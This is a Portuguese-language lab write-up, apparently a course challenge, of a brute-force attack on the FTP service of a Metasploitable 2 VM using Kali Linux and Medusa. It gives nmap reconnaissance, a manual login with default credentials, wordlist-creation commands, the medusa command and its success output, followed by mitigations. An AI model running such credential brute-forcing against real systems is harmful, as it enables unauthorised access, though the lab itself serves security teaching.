# DESAFIO: Ataque de Força Bruta em FTP com Kali Linux + Medusa

## Descrição

Este projeto demonstra um ataque **de força bruta** contra o serviço
**FTP** da máquina vulnerável **Metasploitable 2**, utilizando a
ferramenta **Medusa** no Kali Linux.\
Também inclui reconhecimento de rede, criação de wordlists e coleta de
evidências.

---

# 1. Ambiente Utilizado

| Máquina | Função | Sistema |
|---|---|---|
| Kali Linux | Atacante | Kali Rolling |
| Metasploitable 2 | Alvo | Ubuntu vulnerável |

Conexão entre as VMs configurada via **Host-Only**.

Para confirmar conectividade:

```bash
ping 192.168.1.32
```

**Resultado:** comunicação 100% funcional.

---

# 2. Reconhecimento com Nmap

Escaneei portas principais:

```bash
nmap -sV -p 21,22,80,139,445 192.168.1.32
```

### Resultado relevante:

- **21/tcp --- FTP (vsftpd 2.3.4)** → vulnerável\
- 22/tcp --- SSH\
- 80/tcp --- Apache\
- 139/445 --- SMB

FTP estava ativo → prioridade do ataque.

---

# 3. Teste Manual no FTP

Antes do ataque automatizado, realizei um login manual:

```bash
ftp 192.168.1.32
Name: msfadmin
Password: msfadmin
```

**Resultado:**

    230 Login successful.

Isso confirmou: - Serviço funcional\

- Credencial real existente

---

# 4. Criação das Wordlists

## **users.txt**

```bash
echo -e "user
msfadmin
admin
root" > users.txt
```

## **pass.txt**

```bash
echo -e "123456
password
qwerty
msfadmin" > pass.txt
```

---

# 5. Ataque de Força Bruta com Medusa

Executei o ataque usando:

```bash
medusa -h 192.168.1.32 -U users.txt -P pass.txt -M ftp -t 6
```

### ✔️ Credencial encontrada:

    ACCOUNT FOUND: Host: 192.168.1.32 User: msfadmin Password: msfadmin [SUCCESS]

O Medusa validou corretamente a senha.

---

# 6. Mitigações Reais

Com base no cenário:

- Trocar FTP por **SFTP ou FTPS**\
- Implementar bloqueio após tentativas falhas\
- Usar senhas longas e complexas\
- Restringir acesso do FTP por IP\
- Desabilitar contas padrão

---

# 7. Conclusão

Neste laboratório foi possível:

- Realizar reconhecimento de serviços\
- Identificar o FTP vulnerável\
- Criar wordlists personalizadas\
- Executar ataque de força bruta com Medusa\
- Encontrar credenciais válidas\
- Documentar evidências

Projeto concluído com sucesso ✔️
